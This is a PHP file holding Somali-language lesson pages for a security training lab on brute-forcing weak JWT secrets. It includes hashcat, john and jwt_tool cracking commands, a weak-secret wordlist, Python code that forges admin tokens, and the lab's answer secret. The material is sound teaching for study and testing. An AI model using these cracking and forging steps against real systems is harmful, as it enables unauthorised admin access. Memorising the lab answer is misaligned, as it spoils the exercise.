<?php
$__lessons = [];

$__lessons['lesson'] = <<<'HTMLEND'
<div class="ls">
<h3>🔓 Weak Secret Brute Force</h3>
<p>HS256 signature-ku secret key-ka ku xidna. Haddii secret-ku daciif yahay (la qiyaasi karo), attacker-ku <b>hashcat</b> ama <b>john</b> tool-ka isticmaalaa si uu offline ku crack gareeyo. Secret uu helo = tokens forge ku sameeyo!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Hashcat JWT Crack</span><button class="cb-copy">⧉ Copy</button></div><pre><code># Save token to file:
echo "eyJhbGc...full_token..." > jwt.txt

# Crack with hashcat (mode 16500 = JWT HS256):
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

# With rules (better coverage):
hashcat -a 0 -m 16500 jwt.txt wordlist.txt -r rules/best64.rule

# Found: secret = "password123"
# Now forge new token with secret!</code></pre></div>
<div class="ls">
<h3>🔐 After Cracking — Forge Token</h3>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Forge with Cracked Secret</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Python (after cracking secret = "password123"):
import jwt

payload = {
    "sub": "1",
    "role": "admin",
    "iat": 1700000000
}

# Forge admin token with cracked secret!
token = jwt.encode(payload, "password123", algorithm="HS256")
print(token)
# → Send as Authorization: Bearer TOKEN</code></pre></div>
<div class="ls">
<h3>📋 Common Weak Secrets</h3>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Weak Secrets Wordlist</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Top weak JWT secrets found in bug bounty:
  secret
  password
  123456
  jwt-secret
  your-256-bit-secret
  mysecret
  secretkey
  changeme
  supersecret
  jwt
  admin
  app_secret
  SECRET_KEY
  
Also try: company name, app name, domain name!</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Lab 6:</b> Weak secret waa "secret123". Token forge garei, admin access hel!</div></div>
HTMLEND;

$__lessons[1] = <<<'HTMLEND'
<div class="ls"><h3>📚 Brute Force JWT</h3>
<p>HS256 offline crack: JWT token waa public (client wuu haystaa). Secret-ku waa hidden. Laakiin hashcat wuxuu calculate gareyaa HMAC(header.payload, guess) oo compares gareeyaa signature. Match = secret found!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">How Hashcat Cracks JWT</span><button class="cb-copy">⧉ Copy</button></div><pre><code>For each word in wordlist:
  computed = HMAC-SHA256(header.payload, word)
  if computed == token_signature:
      print("CRACKED! Secret:", word)
      break

Speed: millions of attempts/second on GPU!
rockyou.txt = 14 million passwords
Fast GPUs = crack in seconds!</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> guess the secret — dictionary attack</div></div>
HTMLEND;

$__lessons[2] = <<<'HTMLEND'
<div class="ls"><h3>📚 Crack Tool</h3>
<p>Hashcat (mode 16500) waa JWT crack-ka ugu wax ku oolka ah,  tool. John the Ripper sidoo kale. jwt-cracker (Node.js) = bruteforce characters. Burp Suite JWT Editor extension = integrated cracking.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Tools</span><button class="cb-copy">⧉ Copy</button></div><pre><code>hashcat -a 0 -m 16500 token.jwt rockyou.txt
  -a 0 = dictionary attack
  -m 16500 = JWT HS256/384/512 mode

john --format=HMAC-SHA256 --wordlist=rockyou.txt token.txt

jwt_tool.py (Python):
  python3 jwt_tool.py TOKEN -C -d wordlist.txt

Burp Suite JWT Editor:
  Right-click JWT → "Brute Force Secret"</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> hashcat — mode 16500</div></div>
HTMLEND;

$__lessons[3] = <<<'HTMLEND'
<div class="ls"><h3>📚 Weak Secrets</h3>
<p>Bug bounty-ga ugu badan JWT secrets la helo: "secret", "password", company name. Developers mararka qaar default values la gataan ama documentation example-yada isticmaalaan. Check GitHub source code too!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Reconnaissance</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Sources for secrets:
  1. rockyou.txt (14M passwords)
  2. GitHub search: "jwt secret" company_name
  3. .env files leaked on GitHub
  4. Documentation examples used as-is
  5. Company name variations

Priority wordlist:
  secret, password, 123456, jwt-secret,
  your-256-bit-secret, [app_name], [company_name]</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> secret123 — common passwords</div></div>
HTMLEND;

$__lessons[4] = <<<'HTMLEND'
<div class="ls"><h3>📚 After Cracking</h3>
<p>Secret helay? Hadda forge ku sameey! Python jwt library ama jwt.io isticmaal si aad cusub token oo claims kasta leh adigu samaysato. Admin role ku geli, tokens expire la'aan samee!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Forge Admin Token</span><button class="cb-copy">⧉ Copy</button></div><pre><code>import jwt
cracked_secret = "secret123"

admin_token = jwt.encode({
    "sub": "1",
    "role": "admin",
    "admin": True,
    "exp": 9999999999  # far future!
}, cracked_secret, algorithm="HS256")

# Use: Authorization: Bearer {admin_token}</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Lab 6:</b> Secret = "secret123". Token forge garei!</div></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> sign new JWT with cracked secret</div></div>
HTMLEND;

$__lessons['flag'] = <<<'HTMLEND'
<div class="ls">
<h3>🚩 Lab 6 — Flag Hel</h3>
<p>Casharaka waa dhammaatay! Hadda lab-ka fur, payload geli, flag-ka copy garei.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Payload</span><button class="cb-copy">⧉ Copy</button></div><pre><code>secret = "secret123"

import jwt
token = jwt.encode({"role":"admin"}, "secret123", algorithm="HS256")</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Tallaabada:</b> Lab 6 → secret='secret123' → admin token forge garei → flag!</div></div>
HTMLEND;

return $__lessons;